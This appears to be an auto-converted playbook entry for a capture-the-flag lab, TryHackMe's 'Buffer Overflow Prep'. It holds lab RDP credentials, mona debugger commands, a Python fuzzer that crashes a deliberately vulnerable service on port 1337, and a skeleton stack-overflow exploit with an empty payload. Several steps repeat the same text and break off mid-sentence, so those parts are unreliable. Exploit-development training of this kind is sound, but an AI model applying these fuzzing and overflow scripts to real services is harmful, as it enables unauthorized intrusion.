---
id: challenge-buffer-overflow-prep-9f5075
name: Buffer Overflow Prep
description: This room uses a 32-bit Windows 7 VM with Immunity Debugger and Putty preinstalled. Windows Firewall and Defender have both been disabled to make exploit writing easier. You can log onto the machine using RDP with the following credentials: admin/password I suggest using the xfreerdp command: xfreerdp /u:admin /p:password /cert:ignore /v:MACHINE_IP /workarea If Windows prompts you to choose a location for your network, choose the "Home" option. On your Desktop there should be a folder called "vulnerable-apps". Inside this folder are a number of binaries which are vulnerable to simple stack bas
category: misc
triggers: [buffer overflow prep, encoding, unknown, buffer, overflow, prep]
tools: [nmap, netcat, python, strings, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-ae8a4a3fb327
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Buffer Overflow Prep

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-ae8a4a3fb327.json` (`TECH-8DD6461BC9CB409E`)
**Source validation:** `imported`

## When to use

- Buffer Overflow Prep
- encoding
- Unknown

## Steps

### 1. Deploy VM

This room uses a 32-bit Windows 7 VM with Immunity Debugger and Putty preinstalled. Windows Firewall and Defender have both been disabled to make exploit writing easier. You can log onto the machine using RDP with the following credentials: admin/password I suggest using the xfreerdp command: xfreerdp /u:admin /p:password /cert:ignore /v:MACHINE_IP /workarea If Windows prompts you to choose a location for your network, choose the "Home" option. On your Desktop there should be a folder called "vu

**Expected:** ┌──(kali㉿kali)-[~] └─$ xfreerdp /u:'admin' /p:'password' /v:{target_ip} /size:85%

### 2. oscp.exe - OVERFLOW1

Right-click the Immunity Debugger icon on the Desktop and choose "Run as administrator". When Immunity loads, click the open file icon, or choose File -> Open. Navigate to the vulnerable-apps folder on the admin user's desktop, and then the "oscp" folder. Select the "oscp" (oscp.exe) binary and click "Open". The binary will open in a "paused" state, so click the red play icon or choose Debug -> Run. In a terminal window, the oscp.exe binary should be running, and tells us that it is listening on

```bash
nc {target_ip} 1337
```

**Expected:** !mona config -set workingfolder c:\mona\%p ... !mona findmsp -distance 600 ... EIP contains normal pattern : ... (offset XXXX) ... !mona bytearray -b "\x00" ... !mona jmp -r esp -cpb "\x00" ... ┌──(kali㉿kali)-[~] └─$ nc {target_ip} 1337 Welcome to OSCP Vulnerable Server! Enter HELP for help. HELP Valid Commands: HELP OVERFLOW1 [value] OVERFLOW2 [value] OVERFLOW3 [value] OVERFLOW4 [value] OVERFLOW5 [value] OVERFLOW6 [value] OVERFLOW7 [value] OVERFLOW8 [value] OVERFLOW9 [value] OVERFLOW10 [value] 

### 3. oscp.exe - OVERFLOW1 (command 2)

Right-click the Immunity Debugger icon on the Desktop and choose "Run as administrator". When Immunity loads, click the open file icon, or choose File -> Open. Navigate to the vulnerable-apps folder on the admin user's desktop, and then the "oscp" folder. Select the "oscp" (oscp.exe) binary and click "Open". The binary will open in a "paused" state, so click the red play icon or choose Debug -> Run. In a terminal window, the oscp.exe binary should be running, and tells us that it is listening on

```bash
#!/usr/bin/env python3

import socket, time, sys

ip = "{target_ip}"

port = 1337
timeout = 5
prefix = "OVERFLOW1 "

string = prefix + "A" * 100

while True:
  try:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
      s.settimeout(timeout)
      s.connect((ip, port))
      s.recv(1024)
      print("Fuzzing with {} bytes".format(len(string) - len(prefix)))
      s.send(bytes(string, "latin-1"))
      s.recv(1024)
  except:
    print("Fuzzing crashed at {} bytes".format(len(string) - len(prefix)))
    sys.exit(0)
  string += 100 * "A"
  time.sleep(1)
```

**Expected:** !mona config -set workingfolder c:\mona\%p ... !mona findmsp -distance 600 ... EIP contains normal pattern : ... (offset XXXX) ... !mona bytearray -b "\x00" ... !mona jmp -r esp -cpb "\x00" ... ┌──(kali㉿kali)-[~] └─$ nc {target_ip} 1337 Welcome to OSCP Vulnerable Server! Enter HELP for help. HELP Valid Commands: HELP OVERFLOW1 [value] OVERFLOW2 [value] OVERFLOW3 [value] OVERFLOW4 [value] OVERFLOW5 [value] OVERFLOW6 [value] OVERFLOW7 [value] OVERFLOW8 [value] OVERFLOW9 [value] OVERFLOW10 [value] 

### 4. oscp.exe - OVERFLOW1 (command 3)

Right-click the Immunity Debugger icon on the Desktop and choose "Run as administrator". When Immunity loads, click the open file icon, or choose File -> Open. Navigate to the vulnerable-apps folder on the admin user's desktop, and then the "oscp" folder. Select the "oscp" (oscp.exe) binary and click "Open". The binary will open in a "paused" state, so click the red play icon or choose Debug -> Run. In a terminal window, the oscp.exe binary should be running, and tells us that it is listening on

```bash
import socket

ip = "{target_ip}"
port = 1337

prefix = "OVERFLOW1 "
offset = 0
overflow = "A" * offset
retn = ""
padding = ""
payload = ""
postfix = ""

buffer = prefix + overflow + retn + padding + payload + postfix

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

try:
  s.connect((ip, port))
  print("Sending evil buffer...")
  s.send(bytes(buffer + "\r\n", "latin-1"))
  print("Done!")
except:
  print("Could not connect.")
```

**Expected:** !mona config -set workingfolder c:\mona\%p ... !mona findmsp -distance 600 ... EIP contains normal pattern : ... (offset XXXX) ... !mona bytearray -b "\x00" ... !mona jmp -r esp -cpb "\x00" ... ┌──(kali㉿kali)-[~] └─$ nc {target_ip} 1337 Welcome to OSCP Vulnerable Server! Enter HELP for help. HELP Valid Commands: HELP OVERFLOW1 [value] OVERFLOW2 [value] OVERFLOW3 [value] OVERFLOW4 [value] OVERFLOW5 [value] OVERFLOW6 [value] OVERFLOW7 [value] OVERFLOW8 [value] OVERFLOW9 [value] OVERFLOW10 [value] 

## Placeholders to review

`OVERFLOW1`, `AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
